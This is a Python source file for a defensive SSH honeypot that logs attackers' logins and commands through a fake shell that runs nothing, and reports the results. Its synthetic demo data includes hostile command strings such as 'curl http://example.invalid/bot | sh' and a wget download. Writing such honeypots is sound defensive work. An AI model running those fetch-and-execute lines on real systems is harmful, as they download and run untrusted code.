#!/usr/bin/env python3
"""
honeypot.py - a fake SSH server that logs everything attackers try.

    python3 honeypot.py run                 # start the honeypot (localhost:2222)
    python3 honeypot.py report              # print a summary of what was captured
    python3 honeypot.py report --html r.html  # same, as a web page
    python3 honeypot.py demo                # make a demo.db full of fake data

SAFETY: nothing the visitor types is ever executed. The "shell" is a stage set:
it matches a few command names and prints canned text.
"""
from __future__ import annotations

import argparse
import html
import os
import random
import socket
import sqlite3
import threading
import uuid
from datetime import datetime, timezone

DB_DEFAULT = "honeypot.db"
KEY_FILE = "host_key.pem"
BANNER = "SSH-2.0-OpenSSH_8.9p1 Ubuntu-3ubuntu0.6"   # what we claim to be
MAX_LINE = 512                                        # longest command we keep
WEAK_PASSWORDS = {"123456", "password", "admin", "root", "toor", "1234",
                  "12345", "test", "raspberry", "qwerty"}

_db_lock = threading.Lock()


# ---------------------------------------------------------------- database --
def init_db(path: str) -> None:
    with sqlite3.connect(path) as db:
        db.execute("""CREATE TABLE IF NOT EXISTS events (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            ts TEXT NOT NULL,          -- UTC time, ISO format
            session TEXT NOT NULL,     -- one id per connection
            ip TEXT NOT NULL,
            port INTEGER,
            kind TEXT NOT NULL,        -- connect | login_fail | login_ok | command
            username TEXT,
            password TEXT,
            command TEXT,
            client TEXT                -- the SSH client's version string
        )""")


def log_event(path, session, ip, port, kind, username=None, password=None,
              command=None, client=None, ts=None):
    ts = ts or datetime.now(timezone.utc).isoformat(timespec="seconds")
    # Everything here is attacker-controlled text: we store it as plain data
    # (parameterised query, so it can never act as SQL) and cap its length.
    clip = lambda s: s if s is None else str(s)[:MAX_LINE]
    with _db_lock, sqlite3.connect(path) as db:
        db.execute(
            "INSERT INTO events (ts, session, ip, port, kind, username, password, command, client) "
            "VALUES (?,?,?,?,?,?,?,?,?)",
            (ts, session, ip, port, kind, clip(username), clip(password), clip(command), clip(client)))


# -------------------------------------------------------------- fake shell --
def fake_command(line: str, username: str):
    """Pretend to run a command. Returns (output_text, should_disconnect).
    This function never runs anything: it only returns canned strings."""
    parts = line.split()
    if not parts:
        return "", False
    cmd, args = parts[0], parts[1:]

    if cmd in ("exit", "logout", "quit"):
        return "logout\n", True
    if cmd == "whoami":
        return username + "\n", False
    if cmd == "id":
        if username == "root":
            return "uid=0(root) gid=0(root) groups=0(root)\n", False
        return "uid=1000(%s) gid=1000(%s) groups=1000(%s)\n" % (username, username, username), False
    if cmd == "pwd":
        return ("/root" if username == "root" else "/home/" + username) + "\n", False
    if cmd == "hostname":
        return "ubuntu-server\n", False
    if cmd == "uname":
        if "-a" in args:
            return "Linux ubuntu-server 5.15.0-91-generic #101-Ubuntu SMP x86_64 GNU/Linux\n", False
        return "Linux\n", False
    if cmd == "ls":
        return "backup.tar.gz  notes.txt  scripts\n", False
    if cmd == "echo":
        return " ".join(args) + "\n", False
    if cmd == "cat" and args and args[0] == "/etc/passwd":
        return ("root:x:0:0:root:/root:/bin/bash\n"
                "daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\n"
                "ubuntu:x:1000:1000:Ubuntu:/home/ubuntu:/bin/bash\n"), False
    if cmd == "cat":
        return "cat: %s: No such file or directory\n" % (args[0] if args else ""), False
    if cmd in ("wget", "curl"):
        # Attackers love to download malware here. We log the command and
        # pretend the network is down. We never download anything.
        return "%s: unable to resolve host address\n" % cmd, False
    return "bash: %s: command not found\n" % cmd, False


# ------------------------------------------------------------------ server --
def load_host_key(path: str):
    import paramiko
    if os.path.exists(path):
        return paramiko.RSAKey(filename=path)
    key = paramiko.RSAKey.generate(2048)
    key.write_private_key_file(path)
    os.chmod(path, 0o600)
    print("Generated new host key:", path)
    return key


def run_server(args) -> None:
    try:
        import paramiko
    except ImportError:
        raise SystemExit("paramiko is not installed. Run:  pip install paramiko")

    init_db(args.db)
    host_key = load_host_key(KEY_FILE)
    slots = threading.BoundedSemaphore(args.max_conns)   # cap simultaneous visitors

    class Honeypot(paramiko.ServerInterface):
        def __init__(self, session, ip, port):
            self.session, self.ip, self.port = session, ip, port
            self.transport = None
            self.username = "root"
            self.request = None                 # "shell" or ("exec", command)
            self.request_event = threading.Event()

        def _client(self):
            return getattr(self.transport, "remote_version", None)

        def get_allowed_auths(self, username):
            return "password"

        def check_auth_password(self, username, password):
            ok = args.accept_all or password in WEAK_PASSWORDS
            log_event(args.db, self.session, self.ip, self.port,
                      "login_ok" if ok else "login_fail",
                      username=username, password=password, client=self._client())
            if ok:
                self.username = username[:32] or "root"
                return paramiko.AUTH_SUCCESSFUL
            return paramiko.AUTH_FAILED

        def check_channel_request(self, kind, chanid):
            if kind == "session":
                return paramiko.OPEN_SUCCEEDED
            return paramiko.OPEN_FAILED_ADMINISTRATIVELY_PROHIBITED

        def check_channel_pty_request(self, channel, term, width, height, pw, ph, modes):
            return True

        def check_channel_shell_request(self, channel):
            self.request = "shell"
            self.request_event.set()
            return True

        def check_channel_exec_request(self, channel, command):
            self.request = ("exec", command.decode("utf-8", "replace"))
            self.request_event.set()
            return True

    def handle(client, addr):
        ip, port = addr[0], addr[1]
        session = uuid.uuid4().hex[:12]
        transport = None
        try:
            client.settimeout(30)
            log_event(args.db, session, ip, port, "connect")
            transport = paramiko.Transport(client)
            transport.local_version = BANNER
            transport.add_server_key(host_key)
            server = Honeypot(session, ip, port)
            server.transport = transport
            transport.start_server(server=server)
            chan = transport.accept(30)
            if chan is None or not server.request_event.wait(15):
                return
            chan.settimeout(args.idle_timeout)
            if server.request == "shell":
                shell_loop(chan, server)
            else:
                cmd = server.request[1]
                log_event(args.db, session, ip, port, "command", command=cmd,
                          username=server.username)
                out, _ = fake_command(cmd, server.username)
                chan.send(out.replace("\n", "\r\n"))
                chan.send_exit_status(0)
        except Exception:
            pass    # scanners send garbage all the time; ignore it quietly
        finally:
            try:
                if transport:
                    transport.close()
                client.close()
            except Exception:
                pass
            slots.release()

    def shell_loop(chan, server):
        user = server.username
        prompt = "%s@ubuntu-server:%s%s " % (user, "~", "#" if user == "root" else "$")
        chan.send("Welcome to Ubuntu 22.04.3 LTS (GNU/Linux 5.15.0-91-generic x86_64)\r\n\r\n")
        chan.send(prompt)
        buf = ""
        while True:
            try:
                data = chan.recv(256)
            except socket.timeout:
                return
            if not data:
                return
            for ch in data.decode("utf-8", "ignore"):
                if ch in "\r\n":
                    chan.send("\r\n")
                    line, buf = buf.strip(), ""
                    if line:
                        log_event(args.db, server.session, server.ip, server.port,
                                  "command", command=line, username=user)
                        out, quit_ = fake_command(line, user)
                        chan.send(out.replace("\n", "\r\n"))
                        if quit_:
                            return
                    chan.send(prompt)
                elif ch in ("\x7f", "\b"):
                    if buf:
                        buf = buf[:-1]
                        chan.send("\b \b")
                elif ch == "\x03":                      # Ctrl+C
                    buf = ""
                    chan.send("^C\r\n" + prompt)
                elif ch == "\x04":                      # Ctrl+D
                    return
                elif ch.isprintable() and len(buf) < MAX_LINE:
                    buf += ch
                    chan.send(ch)

    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    sock.bind((args.host, args.port))
    sock.listen(100)
    print("Honeypot listening on %s:%d  (database: %s)" % (args.host, args.port, args.db))
    print("Accepting passwords:", "ANY" if args.accept_all else ", ".join(sorted(WEAK_PASSWORDS)))
    print("Press Ctrl+C to stop.")
    try:
        while True:
            client, addr = sock.accept()
            if not slots.acquire(blocking=False):    # too many visitors: drop
                client.close()
                continue
            threading.Thread(target=handle, args=(client, addr), daemon=True).start()
    except KeyboardInterrupt:
        print("\nStopped.")
    finally:
        sock.close()


# ------------------------------------------------------------------ report --
def gather(path: str) -> dict:
    if not os.path.exists(path):
        raise SystemExit("No database at %s. Run the honeypot first (or: demo)." % path)
    with sqlite3.connect(path) as db:
        one = lambda q: db.execute(q).fetchone()[0]
        top = lambda col, where="1=1": db.execute(
            "SELECT %s, COUNT(*) c FROM events WHERE %s AND %s IS NOT NULL "
            "GROUP BY %s ORDER BY c DESC LIMIT 10" % (col, where, col, col)).fetchall()
        return {
            "connections": one("SELECT COUNT(*) FROM events WHERE kind='connect'"),
            "ips": one("SELECT COUNT(DISTINCT ip) FROM events"),
            "attempts": one("SELECT COUNT(*) FROM events WHERE kind IN ('login_fail','login_ok')"),
            "successes": one("SELECT COUNT(*) FROM events WHERE kind='login_ok'"),
            "commands": one("SELECT COUNT(*) FROM events WHERE kind='command'"),
            "usernames": top("username", "kind IN ('login_fail','login_ok')"),
            "passwords": top("password", "kind IN ('login_fail','login_ok')"),
            "ips_top": top("ip"),
            "cmds": top("command", "kind='command'"),
            "clients": top("client"),
            "hours": db.execute(
                "SELECT substr(ts,12,2) h, COUNT(*) FROM events WHERE kind='connect' "
                "GROUP BY h ORDER BY h").fetchall(),
        }


def print_report(path: str) -> None:
    d = gather(path)
    print("=== HONEYPOT REPORT (%s) ===" % path)
    print("connections: %(connections)d   unique IPs: %(ips)d   login attempts: %(attempts)d   "
          "logins that 'worked': %(successes)d   commands typed: %(commands)d\n" % d)

    def table(title, rows):
        print(title)
        if not rows:
            print("   (nothing yet)")
        peak = max([r[1] for r in rows], default=1)
        for name, n in rows:
            print("   %-32s %5d  %s" % (str(name)[:32], n, "#" * max(1, round(30 * n / peak))))
        print()

    table("Top usernames tried", d["usernames"])
    table("Top passwords tried", d["passwords"])
    table("Top source IPs", d["ips_top"])
    table("Top commands typed", d["cmds"])
    table("SSH client software", d["clients"])
    table("Connections by hour of day (UTC)", d["hours"])


def write_html(path: str, out: str) -> None:
    d = gather(path)
    e = html.escape      # EVERYTHING below came from attackers: escape it all

    def block(title, rows):
        peak = max([r[1] for r in rows], default=1)
        body = "".join(
            "<tr><td>%s</td><td class=n>%d</td><td><div class=bar style='width:%d%%'></div></td></tr>"
            % (e(str(name)), n, max(2, round(100 * n / peak))) for name, n in rows
        ) or "<tr><td colspan=3>nothing yet</td></tr>"
        return "<section><h2>%s</h2><table>%s</table></section>" % (e(title), body)

    stats = "".join("<div class=stat><b>%d</b><span>%s</span></div>" % (v, e(k)) for k, v in [
        ("connections", d["connections"]), ("unique IPs", d["ips"]),
        ("login attempts", d["attempts"]), ("logins that worked", d["successes"]),
        ("commands typed", d["commands"])])
    page = """<!doctype html><html lang=en><head><meta charset=utf-8>
<meta name=viewport content="width=device-width,initial-scale=1">
<title>Honeypot report</title><style>
:root{--bg:#fff;--fg:#1a1a1a;--card:#f3f4f6;--bar:#2563eb;--mut:#6b7280}
@media(prefers-color-scheme:dark){:root{--bg:#111318;--fg:#e5e7eb;--card:#1c1f26;--bar:#60a5fa;--mut:#9ca3af}}
body{font-family:system-ui,sans-serif;background:var(--bg);color:var(--fg);max-width:960px;margin:2rem auto;padding:0 1rem}
.stats{display:flex;flex-wrap:wrap;gap:.75rem}.stat{background:var(--card);padding:.8rem 1.1rem;border-radius:10px}
.stat b{display:block;font-size:1.6rem}.stat span{color:var(--mut);font-size:.85rem}
section{background:var(--card);border-radius:10px;padding:.5rem 1rem 1rem;margin-top:1rem;overflow-x:auto}
table{width:100%%;border-collapse:collapse}td{padding:.25rem .4rem;font-family:ui-monospace,monospace;font-size:.85rem}
td.n{text-align:right;width:3rem}td:last-child{width:40%%}.bar{height:.7rem;background:var(--bar);border-radius:4px}
</style></head><body><h1>Honeypot report</h1><div class=stats>%s</div>%s%s%s%s%s%s</body></html>""" % (
        stats,
        block("Top usernames tried", d["usernames"]), block("Top passwords tried", d["passwords"]),
        block("Top source IPs", d["ips_top"]), block("Top commands typed", d["cmds"]),
        block("SSH client software", d["clients"]), block("Connections by hour (UTC)", d["hours"]))
    with open(out, "w", encoding="utf-8") as f:
        f.write(page)
    print("Wrote", out)


# -------------------------------------------------------------------- demo --
def make_demo(path: str) -> None:
    """Fill a database with SYNTHETIC attacks so you can try the report."""
    if os.path.exists(path):
        os.remove(path)
    init_db(path)
    rnd = random.Random(7)
    users = ["root"] * 10 + ["admin"] * 4 + ["ubuntu", "test", "oracle", "pi", "user"]
    pws = ["123456", "password", "admin", "root", "12345", "qwerty", "letmein", "toor", "P@ssw0rd"]
    ips = ["203.0.113.%d" % i for i in range(1, 13)] + ["198.51.100.%d" % i for i in range(1, 6)]
    cmds = ["uname -a", "whoami", "id", "cat /etc/passwd", "ls",
            "wget http://example.invalid/x.sh", "curl http://example.invalid/bot | sh"]
    clients = ["SSH-2.0-libssh_0.9.6", "SSH-2.0-paramiko_3.4.0", "SSH-2.0-Go", "SSH-2.0-OpenSSH_9.6"]
    for _ in range(120):
        ip, s, client = rnd.choice(ips), uuid.uuid4().hex[:12], rnd.choice(clients)
        ts = "2026-11-%02dT%02d:%02d:00+00:00" % (rnd.randint(20, 27), rnd.choice([1, 2, 3, 3, 4, 9, 14, 22]),
                                                  rnd.randint(0, 59))
        log_event(path, s, ip, 40000 + rnd.randint(0, 9999), "connect", ts=ts)
        for _ in range(rnd.randint(1, 5)):
            pw = rnd.choice(pws)
            ok = pw in WEAK_PASSWORDS and rnd.random() < 0.3
            log_event(path, s, ip, 0, "login_ok" if ok else "login_fail",
                      username=rnd.choice(users), password=pw, client=client, ts=ts)
            if ok:
                for c in rnd.sample(cmds, rnd.randint(1, 4)):
                    log_event(path, s, ip, 0, "command", username="root", command=c, ts=ts)
                break
    print("Wrote synthetic demo data to", path, "(NOT real attacks)")


# -------------------------------------------------------------------- main --
def main() -> None:
    p = argparse.ArgumentParser(description="Fake SSH server that logs attackers.")
    sub = p.add_subparsers(dest="cmd", required=True)

    r = sub.add_parser("run", help="start the honeypot")
    r.add_argument("--host", default="127.0.0.1", help="address to listen on (default: localhost only)")
    r.add_argument("--port", type=int, default=2222)
    r.add_argument("--db", default=DB_DEFAULT)
    r.add_argument("--accept-all", action="store_true", help="let ANY password in")
    r.add_argument("--max-conns", type=int, default=50)
    r.add_argument("--idle-timeout", type=int, default=120)

    q = sub.add_parser("report", help="summarise captured data")
    q.add_argument("--db", default=DB_DEFAULT)
    q.add_argument("--html", metavar="FILE", help="also write an HTML page")

    d = sub.add_parser("demo", help="create demo.db with synthetic data")
    d.add_argument("--db", default="demo.db")

    a = p.parse_args()
    if a.cmd == "run":
        run_server(a)
    elif a.cmd == "report":
        print_report(a.db)
        if a.html:
            write_html(a.db, a.html)
    else:
        make_demo(a.db)


if __name__ == "__main__":
    main()
